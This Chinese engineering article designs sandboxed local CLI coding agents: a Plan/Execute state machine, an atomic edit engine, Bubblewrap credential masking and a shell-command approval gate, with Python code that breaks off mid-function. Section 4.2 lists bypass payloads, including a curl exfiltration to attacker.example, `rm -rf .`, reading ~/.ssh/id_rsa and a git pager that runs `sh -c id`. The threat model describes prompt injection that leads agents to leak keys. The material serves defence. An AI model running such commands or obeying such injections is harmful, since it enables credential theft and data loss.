---
title: "CLI 编程智能体与本地受治理 Agent OS 架构：Plan/Execute 状态机、原子编辑与 Bubblewrap 沙箱"
slug: cli-coding-agent-governed-agent-os-architecture
date: 2026-12-14
tag: Coding Agent 架构
tagClass: tag-emerald
category: AI Agent
series: ai-agent
seriesOrder: 16
description: "从 Claude Code、Doraemon Code 与 Navi 的底层工程切入，深度拆解读写分离 Plan/Execute 状态机、乐观锁与 AST 校验原子编辑引擎、Linux Bubblewrap 零特权沙箱、Git Worktree 并发隔离及前缀缓存友好的上下文压缩。"
featured: true
featuredStats:
  - label: 控制流架构
    value: Plan / Execute FSM
  - label: 本地内核沙箱
    value: Bubblewrap (bwrap)
  - label: 前缀缓存命中
    value: "> 90% KV Reuse"
extraTags:
  - Coding Agent
  - Bubblewrap Sandbox
  - Agent OS
  - Context Compaction
  - Git Worktree
---

> [!NOTE] 核心速览 (TL;DR)
> - **本地受治理 Agent OS 的定位与工程边界**：云端多租户场景依赖 [Firecracker MicroVM 硬件虚拟化沙箱](/articles/agent-sandbox-firecracker-microvm-snapshot-isolation/)阻断共享内核逃逸，但本地工作站需要 `< 5 ms` 零守护进程启动、零 `/dev/kvm` 依赖且能零拷贝复用本机 Git/LSP/编译缓存的底座。以 **Claude Code**、**Doraemon Code** 与 **Navi** 为代表的本地 CLI 编程智能体与个人 Agent OS，依托声明式 `Capability Manifest`、持久化 `Goal/Run` 状态机、Linux **Bubblewrap (`bwrap`)** 零特权沙箱与 **`git worktree`** 并发隔离构筑最小权限边界。
> - **控制流解耦与 KV 前缀缓存经济学**：无约束单循环 ReAct 在 50 步跨模块重构中极易触发“未读全依赖即改文件”的修改抖动；在**工具调度器（Tool Dispatcher）**物理强约束只读 `PLAN` 模式，产出含 `Re-plan Triggers` 的结构化计划后再切入 `EXECUTE` 与有界失败回退，可彻底根治盲目试错。在成本侧，40 轮从 `8K` 增至 `160K`（累计 `3.36M` 输入）的会话在 `90%` 缓存读取折扣下，守住 Byte-0 前缀不变可将输入账单压降 **`~6.9×`**；而**双水位离散压缩（`85% -> 30%`）**替代滑动窗口后，长窗口 KV 复用率可稳居 **`> 90%`**。
> - **四阶确定性原子编辑引擎**：LLM 手写带行号的 Unified Diff（`@@ -142,7 +142,9 @@`）在大文件上普遍面临 `10%–25%` 补丁拒收率。生产级 `edit_file` 通过四道硬闸门消除写入风险：**先读后写 + SHA-256 乐观并发锁**、**精确/缩进归一化唯一匹配（`occurrences == 1`）**、**内存态 `ast.parse`/Tree-Sitter 语法门禁**以及**同目录临时文件 + `os.fsync()` + `os.replace()` 的 POSIX 原子提交**。

## 一、本地 CLI 编程智能体与受治理 Agent OS：为什么云端 Firecracker 不能直接搬进笔记本？

在[AI Agent 安全沙箱终极架构](/articles/agent-sandbox-firecracker-microvm-snapshot-isolation/)中，我们剖析了云端多租户 Agent 与 RL Rollout 集群为何必须采用 **AWS Firecracker MicroVM**。当平台同时向公网互不信任租户开放任意代码执行时，共享宿主机 Ring 0 内核无法抵御内核零日提权，硬件级 VT-x/AMD-V 隔离是绝对底线。

但切回工程师日常使用的**本地开发工作站**与**个人受治理 Agent 操作系统（Local-First Governed Agent OS）**时，工程约束与威胁模型完全不同：

1. **硬件门槛与本地工具链割裂**：许多开发机与受限 Linux 终端并不暴露 `/dev/kvm`；若把 `pytest`、`cargo check` 或 `git diff` 迁入独立虚拟机，持续同步数 GB 仓库、构建缓存（`target/`、`node_modules/`、`.venv/`）与本地 LSP 语言服务器索引的 I/O 桥接开销将直接摧毁交互体验。
2. **从“侧边栏补全”演进为“本地受治理 OS 控制面”**：前沿[AI 编程智能体工作流](/articles/ai-coding-mastery/)正迅速收敛到三种典型实践——**Claude Code** 的终端原生读写与 Plan/Execute 分层、开源本地编程智能体 **Doraemon Code** 的 `plan` / `review` / `build` 统一运行时（集成 39+ 工作区/AST 工具、Skills 动态挂载与 MCP 扩展总线），以及个人 Agent OS **Navi** 的声明式 Schema 校验 `Capability Manifest`、持久化 `Goal/Run` 状态机、分层作用域记忆、Linux `bwrap` 沙箱与 CLI/FastAPI/IM 连接器矩阵。
3. **本地威胁模型核心是“越权误伤与凭据外泄”**：单用户终端的首要风险并非跨租户内核零日攻击，而是 LLM 幻觉误删工作区外目录、`git reset --hard` 销毁未提交代码，或阅读外部 Issue/文档时触发**间接提示词注入**，窃取 `~/.ssh`、`~/.aws` 与 `.env` 密钥并通过 `curl` 外传。

结合[Docker 内核第一性原理](/articles/docker-internals-namespace-cgroups-overlayfs/)，下表在统一标尺下横评四类本地与云端执行底座：

| 评估维度 | 裸进程直跑 (`subprocess`) | Docker 容器 (`runc` + `dockerd`) | Linux `Bubblewrap (bwrap)` | Firecracker MicroVM (KVM) |
| :--- | :--- | :--- | :--- | :--- |
| **隔离边界** | 无（继承全部宿主权限、文件与网络） | Namespace + cgroups + Seccomp（共享内核） | 非特权 Namespace（`USER`/`NS`/`PID`/`NET`/`IPC`/`UTS`，共享内核） | 硬件虚拟化（VT-x / AMD-V）+ 独立 Guest 内核 |
| **Root / 守护进程** | 无需 root，无守护进程 | 依赖 `dockerd` 守护进程或 Rootless 复杂配置 | **零 root、零常驻守护进程**（按次 `clone/exec` 即用即毁） | 需 `/dev/kvm` 与特权 `jailer` / TAP 编排服务 |
| **冷启动延迟** | `< 2 ms` | `150 ~ 500 ms`（镜像层挂载与容器初始化） | **`< 5 ms`**（内核轻量命名空间切换 + `pivot_root`） | 冷启动 `< 125 ms`；快照恢复 `< 15 ms` |
| **Git / LSP / 缓存协同** | 原生共享但毫无边界 | `-v` 挂载易遇 UID 属主错位与大目录 I/O 抖动 | **路径级 `--ro-bind`/`--bind` 零拷贝透传**，UID 天然一致 | 需跨 VM 同步代码与编译产物，难以共享宿主 LSP |
| **凭据与网络收敛** | 极弱（`~/.ssh`、`.env` 与 `env` 全暴露） | 需手动配置卷遮蔽与 `--network=none` | **声明式单行遮蔽**：`--tmpfs ~/.ssh`、`--ro-bind /dev/null .env`、`--clearenv`、`--unshare-net` | 独立 Guest 天然无宿主凭据，通过 `vsock` 代理出网 |
| **适用场景** | 仅限人类手工执行的完全受信命令 | CI 构建复现与标准镜像分发 | **本地 CLI Coding Agent、个人 Agent OS（Claude Code / Doraemon Code / Navi）** | **云端多租户 Agent 平台、第三方代码评估、RL Rollout** |

可见 **Local `bwrap` 与 Cloud Firecracker 构成互补光谱**：本地受治理 Agent OS 在 `< 5 ms` 延迟内守住文件写边界、密钥遮蔽与默认断网，同时保持 `100%` 原生编译吞吐与本机工具链零摩擦协同。

---

## 二、Plan / Execute 状态机与 KV 前缀缓存经济学

朴素的单循环 ReAct 把 40 个读写与终端工具一次性交给模型，在 50 步跨文件重构中往往迅速崩溃：**未通读跨文件依赖就过早写入导致修改抖动（Edit Thrashing）**；提示词里的软约束在长上下文中漂移失效；测试连续报错时陷入死循环并每轮重放超 `100K` Token 烧穿预算。

### 2.1 调度器强约束的读写分离状态机（`PLAN` / `EXECUTE` / `RE-PLAN`）

正如[AI Agent 控制流演进：有限状态机与确定性图执行](/articles/agent-loop-state-machine/)所强调的，高可靠 Agent 依赖**确定性代码控制面**而非提示词祈祷。生产级 CLI 编程智能体将工具路由器与状态机硬耦合：

1. **物理只读 `PLAN` 态**：调度器在 `run_phase == "PLAN"` 时，**在工具路由层直接拒绝** `edit_file`、`write_file`、`delete_file` 及任何非观测性 Shell 命令，仅开放只读检索与 `git status`/`diff`/`log`。哪怕模型遭遇注入强行调用写工具，调度器也直接返回 `ERR_READ_ONLY_MODE` 而绝不触碰磁盘。规划结束必须输出经 Schema 校验（可配合[XGrammar 结构化约束解码](/articles/structured-output-constrained-decoding-xgrammar-fsm/)）的 **Handoff Plan**：受影响文件清单、有序原子步骤、验收预言机（如 `pytest` / `tsc`）以及显式 **`Re-plan Triggers`**。
2. **沙箱 `EXECUTE` 态**：经用户审批或策略放行后持久化 `Goal/Run` 检查点（SQLite WAL 支持断线续跑），依次通过原子编辑器落盘并在 `bwrap` 断网沙箱内执行验收。
3. **有界失败升级回 `PLAN`**：若同一验收连续失败 $K = 3$ 次，或执行中暴露未映射的跨模块依赖冲突，状态机自动**收回写权限并回退 `PLAN` 态**，注入精简失败诊断重新规划，杜绝盲目局部打补丁。

```mermaid
flowchart TD
    START(["User Goal / CLI Task"]) --> PLAN["State: PLAN (Dispatcher Read-Only Lock)"]

    subgraph P1["Phase 1: Read-Only Exploration & Planning"]
        direction TB
        PLAN --> RO["Allowed: read_file / grep / AST / git log"]
        RO --> GATE{"Tool Dispatcher:<br/>Mutation Call?"}
        GATE -->|"Yes (edit/write/mutating shell)"| DENY["Hard Reject: ERR_READ_ONLY_MODE"]
        DENY --> RO
        GATE -->|"No (Dependencies mapped)"| HANDOFF["Emit Handoff Plan<br/>(Files, Steps, Oracle, Re-plan Triggers)"]
    end

    HANDOFF --> APPROVE{"Human Approval /<br/>Policy Gate?"}
    APPROVE -->|"Revise"| PLAN
    APPROVE -->|"Approved"| EXEC["State: EXECUTE (Persist Goal/Run WAL)"]

    subgraph P2["Phase 2: Sandboxed Execution & Verification"]
        direction TB
        EXEC --> PATCH["AtomicCodeEditor<br/>(SHA-256 + Unique Match + AST + os.replace)"]
        PATCH --> TEST["bwrap Offline Sandbox<br/>(pytest / cargo test / tsc)"]
        TEST --> OK{"Oracle Passed?"}
        OK -->|"No"| LIMIT{"Failures >= K or<br/>Unmapped Dependency?"}
        LIMIT -->|"No (Retry < K)"| PATCH
    end

    LIMIT -->|"Yes (Trigger Re-plan)"| ESC["Revoke Write Lock & Inject Failure Digest"]
    ESC --> PLAN
    OK -->|"Yes"| DONE(["State: COMPLETED (Diff Review)"])
```

### 2.2 T 轮会话的 KV 前缀缓存成本与延迟推导

结合[前缀缓存与 RadixAttention 底层机理](/articles/prefix-caching-radix-attention-internals/)，KV 缓存复用的铁律是**从第 0 个 Token 开始的逐字节严格最长公共前缀（LCP）匹配**。对于持续 $T$ 轮的编程会话，第 $t$ 轮输入总长 $L_t = S_{\text{prefix}, t} + \Delta S_t$，输出为 $O_t$，总成本为：

$$C_{\text{total}} = \sum_{t=1}^{T} \Big( S_{\text{prefix}, t} \cdot p_{\text{cache\_read}} + \Delta S_t \cdot p_{\text{input}} + O_t \cdot p_{\text{output}} \Big)$$

代入典型大型重构基准：$T = 40$ 轮，初始静态前缀 $L_1 = 8{,}000$ Token，在 `200K` 窗口内线性增长至 $L_{40} = 160{,}000$ Token（每轮平均净增 $\Delta S_t \approx 3{,}897$ Token）。

- **累计输入总量**：

$$N_{\text{in}} = \sum_{t=1}^{40} L_t = \frac{8{,}000 + 160{,}000}{2} \times 40 = 3{,}360{,}000 \text{ tokens} \quad (3.36\text{M})$$

- **严格 Append-Only 前缀复用**：第 1 轮冷启动计算 `8K`，之后每轮复用 $S_{\text{prefix}, t} = L_{t-1}$。全会话未命中增量总和恰好等于终态长度 $\sum \Delta S_t = 160{,}000$ Token（`4.76%`），命中前缀总计 $3{,}200{,}000$ Token（理想 **`95.24%`**，计入 `64`-Token KV 块对齐后约 **`95.0%`**）。
- **费用与 TTFT 对比**：按前沿编码模型参考单价（输入 `$3.00 / 1M`，标准 `90%` 缓存读取折扣 $p_{\text{cache\_read}} = 0.1 \times p_{\text{input}} =$ `$0.30 / 1M`）：
  - **缓存击穿循环（`0%` 命中）**：输入成本 `3.36 × $3.00 =` **`$10.08`**；
  - **Byte-0 前缀不变循环（`~95.0%` 有效命中）**：等效单价倍率为 $0.95 \times 0.1 + 0.05 \times 1.0 = 0.145$，输入账单直接压低 $1 / 0.145 \approx$ **`6.90×`**！按理想 `95.24%` 算仅需 `3.20 × $0.30 + 0.16 × $3.00 =` **`$1.44`**（`7.00×`）；即便计入部分云厂商 `1.25×` 缓存写入溢价（`$1.56`），仍省 **`6.46×`**。同时 Prefill 计算量从第 35 轮的 `140K` 降至 `~3.9K`，首字延迟（TTFT）从十余秒回落至亚秒级。

### 2.3 三大“静默前缀缓存杀手”与双水位离散压缩（`85% -> 30%`）

生产系统中最常令前缀缓存形同虚设的三大隐蔽 Bug 分别是：
1. **向 System Prompt 头部注入每轮时间戳或实时状态**：诸如 `Current UTC: 2026-12-14T09:12:41Z` 每轮变异 Byte-0，令整条 `100K` KV 缓存命中率归零；动态遥测必须统一追加在对话尾部消息中。
2. **非确定性的 MCP/工具 JSON 键序与中途热修改工具表**：工具定义紧邻 System Prompt 之后、全部对话历史之前；必须对工具列表按名称排序并以 `json.dumps(..., sort_keys=True)` 固化快照，避免中途改动头部 Schema。
3. **天真的单轮 FIFO 滑动窗口截断**：在[上下文工程指南](/articles/context-engineering-guide/)中，当窗口触顶（如 `128K`）时执行 `messages.pop(0)` 会把后续所有消息的 Token 偏移向左平移，导致饱和后的**每一轮**都只剩头部 `8K` 系统提示词命中，超过 `115K` 的对话历史**每轮 `100%` 失效**！

工程正解是**双水位离散压缩（Two-Watermark Discrete Compaction，`85% -> 30%`）**：上下文未达 `85%`（`108.8K`）前严格 Append-Only 零改动；触线时触发**一次**语义检查点压缩，保留静态系统前缀、结构化状态摘要（目标、已验证文件哈希、失败黑名单、活跃 Plan）及最近若干轮原文，一次性回落至 `30%`（`38.4K`）。如第 5 节 40 轮实测所示（`128K` 窗口、`8K` 静态前缀、`+4.5K`/轮），双水位仅触发 **2 次**重置（滑动窗口为 **14 次**），KV 命中率从 **`50.14%`** 飙升至 **`90.55%`**，输入账单从 **`$5.82`** 压降至 **`$1.42`**（节省 **`4.11×`**，相对 Byte-0 击穿的 **`$10.61`** 节省 **`7.50×`**）。

---

## 三、确定性代码编辑引擎：四阶原子补丁为何完胜行号 Unified Diff？

早期编程 Agent 习惯要求 LLM 输出标准 Unified Diff（`@@ -142,7 +142,9 @@`），但在数百行以上的生产源码中补丁拒收率高达 **`10%–25%`**。自回归模型擅长局部语义模式，却极不擅长精确的绝对行号计数：前置编辑引发的 Off-by-One 行漂移、Hunk 行数误算以及深层嵌套中的上下文空格幻觉，会反复导致 `git apply` 失败并白烧修复轮次。

生产级 `edit_file` 引擎将代码修改改造成四阶确定性事务：

1. **工作区路径收敛 + 先读后写与 SHA-256 乐观并发锁**：所有路径先经 `resolve().is_relative_to(workspace_root)` 封死 `../` 与恶意符号链接穿越；编辑器在内存记录每次 `read_file` 的 SHA-256 摘要，禁止未读盲写，且写入前复算磁盘哈希——若人类工程师同时在 IDE 里修改了该文件或外部切了分支，立即抛出 `stale_file_conflict` 中止覆盖。
2. **多级唯一目标解析（Exact $\to$ 缩进归一化 + 严格 `occurrences == 1` 守卫）**：放弃行号，采用 `(target, replacement)` 内容锚定。Tier 1 优先做精确子串匹配，**仅当 `count == 1` 放行**，`> 1` 直接以歧义错误拒收（绝不误改多个同名调用点）；若精确匹配为 `0`，降级至 Tier 2 行尾裁剪与缩进偏移归一化匹配（专治 LLM 漏写 4/8 空格外层缩进的常见失误），同样严格要求唯一匹配窗口，并按源码与目标块的首行缩进差值无损重排 `replacement` 缩进。大型 IDE 集成还可叠加 Tier 3 Tree-Sitter/LSP 符号节点替换。
3. **落盘前内存态语法门禁（`ast.parse` / Tree-Sitter）**：写入磁盘前直接在内存中解析候选文本（Python 调 `ast.parse`，TS/Go/Rust 用 Tree-Sitter）。一旦因输出截断产生括号未闭合或缩进语法错误，当场拦截并返回精确行号报错供模型自修复，磁盘源码分毫未损。
4. **POSIX 原子提交（同目录临时文件 + `os.fsync()` + `os.replace()`）**：禁用会先将文件截断为 0 字节的 `open(path, "w")`（遭遇 `SIGINT` 或 OOM 必留撕裂文件）。必须在**目标文件同一父目录**创建临时文件（避免跨挂载点触发 `EXDEV` 丧失原子性），写完后执行 `flush()` + `os.fsync(fd)` 刷盘并继承原 `st_mode` 权限，最终调用 `os.replace()`（映射 Linux `rename(2)`）原子切换目录项指针。

---

## 四、零特权内核沙箱：`Bubblewrap (bwrap)`、能力清单与 `git worktree` 并发隔离

### 4.1 Linux `Bubblewrap (bwrap)` 命名空间与凭据遮蔽

`Bubblewrap`（`bwrap`）是现代 Linux 本地 Agent 运行时（如 **Navi** 与 Claude Code Linux 沙箱）的核心隔离基座：在支持非特权用户命名空间的 Linux 内核上**无需 `root`、无需 `setuid`、无需守护进程**，`< 5 ms` 即可构建受限进程视图：

- **六维命名空间隔离**：`--unshare-user`（`CLONE_NEWUSER` 免 root 建命名空间）、`--unshare-pid`（`CLONE_NEWPID` 隔离进程树，看不见宿主进程）、`--unshare-ipc` / `--unshare-uts`（隔离 IPC 与主机名），以及核心的 **`--unshare-net`（`CLONE_NEWNET` 默认断网）**——仅留孤立回环接口，直接掐断供应链木马或提示注入的数据外传链路。
- **最小化根文件系统与 merged-`/usr` 适配**：先以 `--tmpfs /` 置空根目录，再只读绑定 `--ro-bind /usr /usr`、`/etc/ld.so.cache`、`/etc/ssl`（在 Ubuntu/Debian/Fedora 等 merged-`/usr` 系统上通过 `--symlink /usr/bin /bin`、`--symlink /usr/lib /lib` 精确还原符号链接），挂载隔离的 `--proc /proc`、`--dev /dev`、`--tmpfs /tmp`，最后仅对当前项目目录开放 `--bind {workspace} {workspace}` 写权限。
- **纵深密钥遮蔽与终端防注入**：通过后序挂载覆盖，用空白 `--tmpfs` 遮蔽 `~/.ssh`、`~/.aws`、`~/.gnupg`、`~/.kube`，并用 **`--ro-bind /dev/null {workspace}/.env`** 把工作区内的 `.env` / `.npmrc` 置为空洞；配合 `--clearenv` 洗空宿主环境变量密钥、`--new-session`（`setsid`）阻断 `TIOCSTI` 终端按键注入以及 `--die-with-parent`（`PR_SET_PDEATHSIG`）杜绝孤儿进程。
- **发行版实操注记**：Ubuntu 24.04+ 默认开启 `kernel.apparmor_restrict_unprivileged_userns=1`，生产部署应直接调用发行版自带官方 AppArmor Profile 的 `/usr/bin/bwrap`。

### 4.2 声明式 `Capability Manifest` 与 Shell 词法逃逸防御

正如[Agent 安全、间接提示注入与 MCP 权限治理](/articles/agent-security-prompt-injection-mcp-permission-governance/)所警示的，沙箱前的命令审批网关绝对不能用朴素的 `cmd.startswith("git diff")`！一旦拼接给 `/bin/sh -c`，以下五类载荷全部能瞬间绕过前缀白名单：
1. **命令串联与重定向**：`git diff && curl https://attacker.example/exfil`、`git diff; rm -rf .`、`git status > ~/.bashrc`；
2. **双引号内仍会求值的命令/进程替换**：`git diff "$(cat ~/.ssh/id_rsa)"`、反引号 ``git diff `id` ``、`<(...)`；
3. **包装器与解释器跳板**：`env pytest`、`xargs`、`timeout`、`eval`、`bash -c`；
4. **合法工具的危险参数**：`git -c core.pager='sh -c id' diff`、`git diff --ext-diff`、`git diff --output=...`；
5. **隐藏换行符走私**：在合法命令后夹带 `\n` 注入第二行指令。

防御策略必须坚持 **Fail-Closed（默认拒绝自动放行）**：先做单引号感知的展开/控制字节扫描，再用 `shlex.shlex(..., posix=True, punctuation_chars=True)` 严格分词并拦截一切 Shell 控制符、包装器二进制和危险工具标志；通过校验的命令以纯 `argv` 数组直接交给 `bwrap ... -- *argv` 走内核 `execve()`，**彻底跳过 `/bin/sh -c`**。凡包含管道或复合语法的命令自动降级为显式人工审批。

### 4.3 `git worktree` 多子智能体并发隔离

在[多智能体协同与并发架构](/articles/multi-agent-collaboration-and-concurrency/)落地到本地仓库时，让多个并行编码子智能体共用同一目录会立刻引发 `.git/index.lock` 锁冲突与未提交 hunk 交错污染。使用原生 `git worktree` 即可毫秒级隔离：

```bash
git worktree add --detach /tmp/agent-worktrees/run-42-auth HEAD
git worktree add --detach /tmp/agent-worktrees/run-42-tests HEAD
```

所有 worktree **零拷贝共享主仓库不可变的 `.git/objects` 对象库**，但各自独占工作树、`HEAD` 与 `.git/worktrees/{id}/index`，再由协调器将每个子智能体的 `bwrap --bind` 严格锁定在各自的 worktree 路径内。各自验收通过后，协调器按序合并并在集成视图跑全量回归，遇冲突即回退 `PLAN` 态，结束后 `git worktree remove --force` 清理。

```mermaid
flowchart TD
    USER["Developer CLI / Local FastAPI / IM Connector"] --> CORE["Governed Agent OS Control Plane"]

    subgraph C1["1. Control Plane & Cache-Aligned Memory"]
        direction TB
        CORE --> FSM["Plan / Execute / Re-plan FSM<br/>(Durable Goal/Run SQLite WAL)"]
        FSM --> COMP["Two-Watermark Compactor (85% -> 30%)<br/>(Byte-0 Static Prefix + Sorted Tool Schema)"]
    end

    subgraph C2["2. Governance & Deterministic Tool Gateway"]
        direction TB
        FSM --> MANI["Capability Manifest<br/>(fs_read / fs_write / exec_prefix / net_egress)"]
        MANI --> SH["Shell Token & Escape Analyzer<br/>(Blocks &&, $(), backticks, env, git -c)"]
        MANI --> ED["AtomicCodeEditor<br/>(SHA-256 Lock + Unique Match + AST + os.replace)"]
    end

    subgraph C3["3. Parallel Worktree & Kernel Sandbox"]
        direction TB
        SH -->|"Direct execve argv (No /bin/sh -c)"| WT["Git Worktree Coordinator<br/>(Zero-Copy .git/objects, Private Index)"]
        ED --> WT
        WT --> BW1["bwrap Sandbox A<br/>(--unshare-user/pid/net + --bind worktree-A + /dev/null .env)"]
        WT --> BW2["bwrap Sandbox B<br/>(--unshare-user/pid/net + --bind worktree-B + /dev/null .env)"]
    end

    BW1 --> MERGE["Deterministic Integration Gate<br/>(Ordered Merge + Regression Oracle)"]
    BW2 --> MERGE
```

---

## 五、完整可运行的 Python 3 参考实现（纯标准库）

以下自包含 Python 3 脚本（零第三方依赖）完整落地了 `CapabilityManifest` + Shell 逃逸门禁 + `bwrap` 命令生成器、四阶 `AtomicCodeEditor` 以及 40 轮 `WatermarkCompactor` 前缀缓存基准测试：

```python
from __future__ import annotations

import ast
import hashlib
import os
import re
import shlex
import tempfile
from dataclasses import dataclass
from pathlib import Path
from typing import Sequence

# 1. Capability Manifest, Shell-Bypass Defense & Linux Bubblewrap (bwrap) Builder
WRAPPERS = frozenset({"env", "eval", "exec", "sudo", "su", "doas", "xargs", "sh", "bash", "zsh", "dash", "timeout", "nohup"})
SHELL_OPS = frozenset({";", "&&", "||", "|", "|&", "&", ">", ">>", "<", "<<", "<<<", "(", ")", "{", "}"})
UNSAFE_GIT_FLAGS = frozenset({"-c", "--config-env", "--exec-path", "--upload-pack", "--receive-pack", "--ext-diff", "--output"})


@dataclass(frozen=True)
class CapabilityManifest:
    workspace_dir: Path
    fs_read_allow: tuple[Path, ...] = ()
    fs_write_allow: tuple[Path, ...] = ()
    exec_prefix_allowlist: tuple[tuple[str, ...], ...] = (
        ("git", "status"), ("git", "diff"), ("git", "log"),
        ("pytest",), ("python3", "-m", "pytest"),
    )
    allow_network: bool = False
    masked_home_dirs: tuple[str, ...] = (".ssh", ".aws", ".gnupg", ".kube")
    masked_workspace_files: tuple[str, ...] = (".env", ".env.local", ".npmrc")


@dataclass(frozen=True)
class CommandDecision:
    auto_approved: bool
    reason: str
    argv: tuple[str, ...] = ()


def _find_unquoted_expansion(cmd: str) -> str | None:
    """Scan outside single quotes for command/process/variable expansions or control bytes."""
    in_single, escaped = False, False
    for i, ch in enumerate(cmd):
        if escaped:
            escaped = False
            continue
        if ch == "\\" and not in_single:
            escaped = True
            continue
        if ch == "'":
            in_single = not in_single
            continue
        if not in_single:
            if ch in ("\n", "\r", "\x00"):
                return "control_byte"
            if ch == "`":
                return "backtick_subst"
            nxt = cmd[i + 1] if i + 1 < len(cmd) else ""
            if ch == "$" and (nxt == "(" or nxt == "{" or nxt.isalpha() or nxt == "_"):
                return "dollar_subst" if nxt == "(" else "var_expansion"
            if ch in ("<", ">") and nxt == "(":
                return "process_subst"
    return None


def analyze_shell_command(command: str, manifest: CapabilityManifest) -> CommandDecision:
    """Fail-closed POSIX tokenizer defeating naive startswith() auto-approval bypasses."""
    cmd = command.strip()
    if not cmd:
        return CommandDecision(False, "empty_command")
    if hit := _find_unquoted_expansion(cmd):
        return CommandDecision(False, f"blocked_expansion:{hit}")
    try:
        lx = shlex.shlex(cmd, posix=True, punctuation_chars=True)
        lx.whitespace_split = True
        tokens = list(lx)
    except ValueError as exc:
        return CommandDecision(False, f"malformed_quotes:{exc}")

    for tok in tokens:
        if tok in SHELL_OPS or re.match(r"^[0-9]*[<>]+", tok):
            return CommandDecision(False, f"blocked_operator:{tok}")

    binary = os.path.basename(tokens[0])
    if binary in WRAPPERS:
        return CommandDecision(False, f"blocked_wrapper:{binary}")
    if binary == "git":
        for tok in tokens[1:]:
            if tok.split("=", 1)[0] in UNSAFE_GIT_FLAGS:
                return CommandDecision(False, f"blocked_git_flag:{tok.split('=', 1)[0]}")

    argv = tuple(tokens)
    for prefix in manifest.exec_prefix_allowlist:
        if argv[: len(prefix)] == prefix:
            return CommandDecision(True, f"allowlist:{' '.join(prefix)}", argv=argv)
    return CommandDecision(False, "not_allowlisted", argv=argv)


def build_bwrap_argv(manifest: CapabilityManifest, inner_argv: Sequence[str]) -> list[str]:
    """Assemble zero-root Linux Bubblewrap (bwrap) argv with credential masking & net isolation."""
    ws = manifest.workspace_dir.resolve()
    argv = [
        "bwrap", "--die-with-parent", "--new-session",
        "--unshare-user", "--unshare-pid", "--unshare-ipc", "--unshare-uts",
    ]
    if not manifest.allow_network:
        argv.append("--unshare-net")

    argv += ["--tmpfs", "/"]
    for sys_dir in ("/usr", "/bin", "/lib", "/lib64", "/etc/alternatives", "/etc/ld.so.cache", "/etc/ssl"):
        p = Path(sys_dir)
        if p.is_symlink():
            argv += ["--symlink", os.readlink(sys_dir), sys_dir]
        elif p.exists():
            argv += ["--ro-bind", sys_dir, sys_dir]
    argv += ["--proc", "/proc", "--dev", "/dev", "--tmpfs", "/tmp"]

    for ro in manifest.fs_read_allow:
        if ro.resolve().exists():
            argv += ["--ro-bind", str(ro.resolve()), str(ro.resolve())]
    for rw in (manifest.fs_write_allow or (ws,)):
        argv += ["--bind", str(rw.resolve()), str(rw.resolve())]

    for rel in manifest.masked_home_dirs:
        cred = Path.home().resolve() / rel
        if cred.exists():
            argv += ["--tmpfs", str(cred)]
    for rel in manifest.masked_workspace_files:
        secret = ws / rel
        if secret.exists():
            argv += ["--ro-bind", "/dev/null", str(secret)]

    return argv + [
        "--chdir", str(ws), "--clearenv",
        "--setenv", "PATH", "/usr/local/bin:/usr/bin:/bin",
        "--setenv", "HOME", "/tmp", "--setenv", "LANG", "C.UTF-8",
        "--", *inner_argv,
    ]


# 2. Stale-Safe, Indentation-Aware, AST-Validated AtomicCodeEditor
class PatchError(RuntimeError):
    pass


class AtomicCodeEditor:
    def __init__(self, workspace_root: Path) -> None:
        self.root = workspace_root.resolve()
        self._digests: dict[Path, str] = {}

    def _resolve(self, path: Path | str) -> Path:
        p = Path(path)
        resolved = (p if p.is_absolute() else self.root / p).resolve()
        if not resolved.is_relative_to(self.root):
            raise PatchError(f"path_escape:{resolved}")
        return resolved

    def read_file(self, path: Path | str) -> str:
        resolved = self._resolve(path)
        raw = resolved.read_bytes()
        self._digests[resolved] = hashlib.sha256(raw).hexdigest()
        return raw.decode("utf-8")

    @staticmethod
    def _unique_patch(source: str, target: str, replacement: str) -> tuple[str, str]:
        if not target:
            raise PatchError("empty_target")
        if (cnt := source.count(target)) == 1:
            return source.replace(target, replacement, 1), "exact"
        if cnt > 1:
            raise PatchError(f"ambiguous_exact:{cnt}")

        src_lines = source.splitlines(keepends=True)
        tgt_lines, rep_lines = target.splitlines(), replacement.splitlines()
        tgt_norm, win = [ln.strip() for ln in tgt_lines], len(tgt_lines)
        hits = [i for i in range(len(src_lines) - win + 1) if [src_lines[i + j].strip() for j in range(win)] == tgt_norm]
        if len(hits) != 1:
            raise PatchError("target_not_found" if not hits else f"ambiguous_norm:{len(hits)}")

        start = hits[0]
        src_ind = next((s[: len(s) - len(s.lstrip())] for s in src_lines[start : start + win] if s.strip()), "")
        tgt_ind = next((t[: len(t) - len(t.lstrip())] for t in tgt_lines if t.strip()), "")
        reind = [
            "\n" if not ln.strip() else f"{src_ind}{ln[len(tgt_ind):] if (tgt_ind and ln.startswith(tgt_ind)) else ln}\n"
            for ln in rep_lines
        ]
        if reind and not src_lines[start + win - 1].endswith("\n"):
            reind[-1] = reind[-1].rstrip("\n")
        return "".join(src_lines[:start] + reind + src_lines[start + win :]), "indent_normalized"

    def edit_file(self, path: Path | str, target: str, replacement: str) -> dict[str, str]:
        resolved = self._resolve(path)
        expected = self._digests.get(resolved)
        if expected is None:
            raise PatchError("read_before_write_required")
        raw = resolved.read_bytes()
        actual = hashlib.sha256(raw).hexdigest()
        if actual != expected:
            raise PatchError(f"stale_file_conflict:{expected[:12]}!={actual[:12]}")

        new_text, tier = self._unique_patch(raw.decode("utf-8"), target, replacement)
        if resolved.suffix == ".py":
            try:
                ast.parse(new_text, filename=str(resolved))
            except SyntaxError as exc:
                raise PatchError(f"ast_syntax_error:L{exc.lineno}:{exc.msg}") from exc

        new_bytes, mode = new_text.encode("utf-8"), resolved.stat().st_mode
        tmp_path: Path | None = None
        try:
            with tempfile.NamedTemporaryFile(dir=resolved.parent, prefix=".patch_", delete=False) as tmp:
                tmp_path = Path(tmp.name)
                tmp.write(new_bytes)
                tmp.flush()
                os.fsync(tmp.fileno())
            os.chmod(tmp_path, mode)
            os.replace(tmp_path, resolved)
        except Exception:
            if tmp_path:
                tmp_path.unlink(missing_ok=True)
            raise

        digest = hashlib.sha256(new_bytes).hexdigest()
        self._digests[resolved] = digest
        return {"path": str(resolved.relative_to(self.root)), "tier": tier, "sha256": digest[:12]}


# 3. Prefix-Cache Economics: Two-Watermark (85% -> 30%) vs Sliding Window
class WatermarkCompactor:
    def __init__(self, limit: int = 128_000, sys_toks: int = 8_000, delta: int = 4_500, blk: int = 64) -> None:
        self.limit, self.sys_toks, self.delta, self.blk = limit, sys_toks, delta, blk

    def _align(self, n: int) -> int:
        return (n // self.blk) * self.blk

    def simulate(self, strategy: str, turns: int = 40, p_in: float = 3.0, disc: float = 0.1) -> dict[str, float | int | str]:
